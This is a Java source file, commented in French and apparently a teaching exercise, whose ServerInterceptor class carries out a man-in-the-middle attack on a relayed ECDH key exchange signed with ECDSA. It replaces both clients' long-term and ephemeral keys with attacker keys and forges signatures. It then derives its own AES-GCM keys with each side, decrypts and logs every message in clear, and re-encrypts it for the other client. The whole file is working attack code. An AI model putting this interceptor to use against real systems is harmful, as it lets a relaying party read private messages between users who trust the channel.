import javax.crypto.*;
import javax.crypto.spec.*;
import java.security.*;
import java.security.spec.*;
import java.util.Base64;

public class ServerInterceptor {

    // Clés éphémères attaquant pour ECDH
    private PublicKey attackerEphemeralPub1, attackerEphemeralPub2;
    private PrivateKey attackerEphemeralPriv1, attackerEphemeralPriv2;

    // Clés long terme attaquant pour ECDSA
    private PublicKey attackerLongTermPub1, attackerLongTermPub2;
    private PrivateKey attackerLongTermPriv1, attackerLongTermPriv2;

    // Clés AES de session
    private SecretKey aesKeyWithClient1;
    private SecretKey aesKeyWithClient2;

    private static final int GCM_TAG_LENGTH = 128;
    private static final int GCM_IV_LENGTH = 12;

    // Suivi du handshake
    // Ordre des messages par client :
    // 1. clé long terme
    // 2. clé éphémère
    // 3. signature
    private String realEphemeralKeyClient1 = null;
    private String realEphemeralKeyClient2 = null;
    private boolean gotLongTermClient1 = false;
    private boolean gotLongTermClient2 = false;
    private boolean gotEphemeralClient1 = false;
    private boolean gotEphemeralClient2 = false;
    private boolean handshakeDone = false;

    public ServerInterceptor() {
        System.out.println("[Server] MITM Attack mode - ECDH + ECDSA interception");
        try {
            KeyPairGenerator gen = KeyPairGenerator.getInstance("EC");
            gen.initialize(new ECGenParameterSpec("secp256r1"));

            KeyPair ep1 = gen.generateKeyPair();
            attackerEphemeralPub1 = ep1.getPublic();
            attackerEphemeralPriv1 = ep1.getPrivate();

            KeyPair ep2 = gen.generateKeyPair();
            attackerEphemeralPub2 = ep2.getPublic();
            attackerEphemeralPriv2 = ep2.getPrivate();

            KeyPair lt1 = gen.generateKeyPair();
            attackerLongTermPub1 = lt1.getPublic();
            attackerLongTermPriv1 = lt1.getPrivate();

            KeyPair lt2 = gen.generateKeyPair();
            attackerLongTermPub2 = lt2.getPublic();
            attackerLongTermPriv2 = lt2.getPrivate();

            System.out.println("[MITM] All attacker key pairs generated.");
        } catch (Exception e) {
            throw new RuntimeException("MITM init failed", e);
        }
    }

    public String onMessageRelay(String message, int fromClient, int toClient) {
        try {
            if (!handshakeDone) {
                return interceptHandshake(message, fromClient, toClient);
            }
            return interceptMessage(message, fromClient, toClient);
        } catch (Exception e) {
            System.out.println("[MITM] Error: " + e.getMessage());
            e.printStackTrace();
            return message;
        }
    }

    private String interceptHandshake(String message, int fromClient, int toClient)
            throws Exception {

        // ── MESSAGE 1 : clé long terme de Client 1 ───────────────────────────
        if (fromClient == 1 && !gotLongTermClient1) {
            gotLongTermClient1 = true;
            System.out.println("[MITM] Got long-term key from Client 1, replacing...");
            // On envoie à Client 2 notre fausse clé long terme 1
            return Base64.getEncoder().encodeToString(attackerLongTermPub1.getEncoded());
        }

        // ── MESSAGE 2 : clé éphémère de Client 1 ─────────────────────────────
        if (fromClient == 1 && gotLongTermClient1 && !gotEphemeralClient1) {
            gotEphemeralClient1 = true;
            realEphemeralKeyClient1 = message;
            System.out.println("[MITM] Got ephemeral key from Client 1, replacing...");
            // On envoie à Client 2 notre fausse clé éphémère 1
            return Base64.getEncoder().encodeToString(attackerEphemeralPub1.getEncoded());
        }

        // ── MESSAGE 3 : signature de Client 1 ────────────────────────────────
        if (fromClient == 1 && gotEphemeralClient1) {
            System.out.println("[MITM] Got signature from Client 1, replacing...");
            // On produit une signature valide pour notre fausse clé éphémère
            // signée avec notre fausse clé long terme 1
            Signature signer = Signature.getInstance("SHA256withECDSA");
            signer.initSign(attackerLongTermPriv1);
            signer.update(attackerEphemeralPub1.getEncoded());
            byte[] fakeSig = signer.sign();
            return Base64.getEncoder().encodeToString(fakeSig);
        }

        // ── MESSAGE 1 : clé long terme de Client 2 ───────────────────────────
        if (fromClient == 2 && !gotLongTermClient2) {
            gotLongTermClient2 = true;
            System.out.println("[MITM] Got long-term key from Client 2, replacing...");
            // On envoie à Client 1 notre fausse clé long terme 2
            return Base64.getEncoder().encodeToString(attackerLongTermPub2.getEncoded());
        }

        // ── MESSAGE 2 : clé éphémère de Client 2 ─────────────────────────────
        if (fromClient == 2 && gotLongTermClient2 && !gotEphemeralClient2) {
            gotEphemeralClient2 = true;
            realEphemeralKeyClient2 = message;
            System.out.println("[MITM] Got ephemeral key from Client 2, replacing...");
            // On envoie à Client 1 notre fausse clé éphémère 2
            return Base64.getEncoder().encodeToString(attackerEphemeralPub2.getEncoded());
        }

        // ── MESSAGE 3 : signature de Client 2 ────────────────────────────────
        if (fromClient == 2 && gotEphemeralClient2) {
            System.out.println("[MITM] Got signature from Client 2, replacing...");
            Signature signer = Signature.getInstance("SHA256withECDSA");
            signer.initSign(attackerLongTermPriv2);
            signer.update(attackerEphemeralPub2.getEncoded());
            byte[] fakeSig = signer.sign();

            deriveAttackerKeys();
            handshakeDone = true;
            return Base64.getEncoder().encodeToString(fakeSig);
        }

        return message;
    }

    private void deriveAttackerKeys() throws Exception {
        KeyFactory kf = KeyFactory.getInstance("EC");
        MessageDigest sha256 = MessageDigest.getInstance("SHA-256");

        // Secret avec Client 1 :
        // Client 1 a reçu attackerEphemeralPub2
        // → on utilise attackerEphemeralPriv2 + vraie clé éphémère Client 1
        PublicKey realPub1 = kf.generatePublic(
            new X509EncodedKeySpec(Base64.getDecoder().decode(realEphemeralKeyClient1)));
        KeyAgreement ka1 = KeyAgreement.getInstance("ECDH");
        ka1.init(attackerEphemeralPriv2);
        ka1.doPhase(realPub1, true);
        aesKeyWithClient1 = new SecretKeySpec(sha256.digest(ka1.generateSecret()), "AES");

        // Secret avec Client 2 :
        // Client 2 a reçu attackerEphemeralPub1
        // → on utilise attackerEphemeralPriv1 + vraie clé éphémère Client 2
        PublicKey realPub2 = kf.generatePublic(
            new X509EncodedKeySpec(Base64.getDecoder().decode(realEphemeralKeyClient2)));
        KeyAgreement ka2 = KeyAgreement.getInstance("ECDH");
        ka2.init(attackerEphemeralPriv1);
        ka2.doPhase(realPub2, true);
        aesKeyWithClient2 = new SecretKeySpec(sha256.digest(ka2.generateSecret()), "AES");

        System.out.println("[MITM] Both AES keys derived. Intercepting all messages.");
    }

    private String interceptMessage(String message, int fromClient, int toClient)
            throws Exception {
        SecretKey decryptKey   = (fromClient == 1) ? aesKeyWithClient1 : aesKeyWithClient2;
        SecretKey reencryptKey = (fromClient == 1) ? aesKeyWithClient2 : aesKeyWithClient1;

        String plainText = decrypt(message, decryptKey);

        System.out.println("=================================");
        System.out.println("[MITM] Message intercepte !");
        System.out.println("De client " + fromClient + " vers client " + toClient);
        System.out.println("[MITM] Contenu en clair : " + plainText);
        System.out.println("=================================");

        return encrypt(plainText, reencryptKey);
    }

    private String decrypt(String base64Message, SecretKey key) throws Exception {
        byte[] ivAndCipher = Base64.getDecoder().decode(base64Message);
        byte[] iv = new byte[GCM_IV_LENGTH];
        byte[] encrypted = new byte[ivAndCipher.length - GCM_IV_LENGTH];
        System.arraycopy(ivAndCipher, 0, iv, 0, GCM_IV_LENGTH);
        System.arraycopy(ivAndCipher, GCM_IV_LENGTH, encrypted, 0, encrypted.length);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.DECRYPT_MODE, key, new GCMParameterSpec(GCM_TAG_LENGTH, iv));
        return new String(cipher.doFinal(encrypted), "UTF-8");
    }

    private String encrypt(String plainText, SecretKey key) throws Exception {
        byte[] iv = new byte[GCM_IV_LENGTH];
        new SecureRandom().nextBytes(iv);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, key, new GCMParameterSpec(GCM_TAG_LENGTH, iv));
        byte[] encrypted = cipher.doFinal(plainText.getBytes("UTF-8"));
        byte[] ivAndCipher = new byte[iv.length + encrypted.length];
        System.arraycopy(iv, 0, ivAndCipher, 0, iv.length);
        System.arraycopy(encrypted, 0, ivAndCipher, iv.length, encrypted.length);
        return Base64.getEncoder().encodeToString(ivAndCipher);
    }
}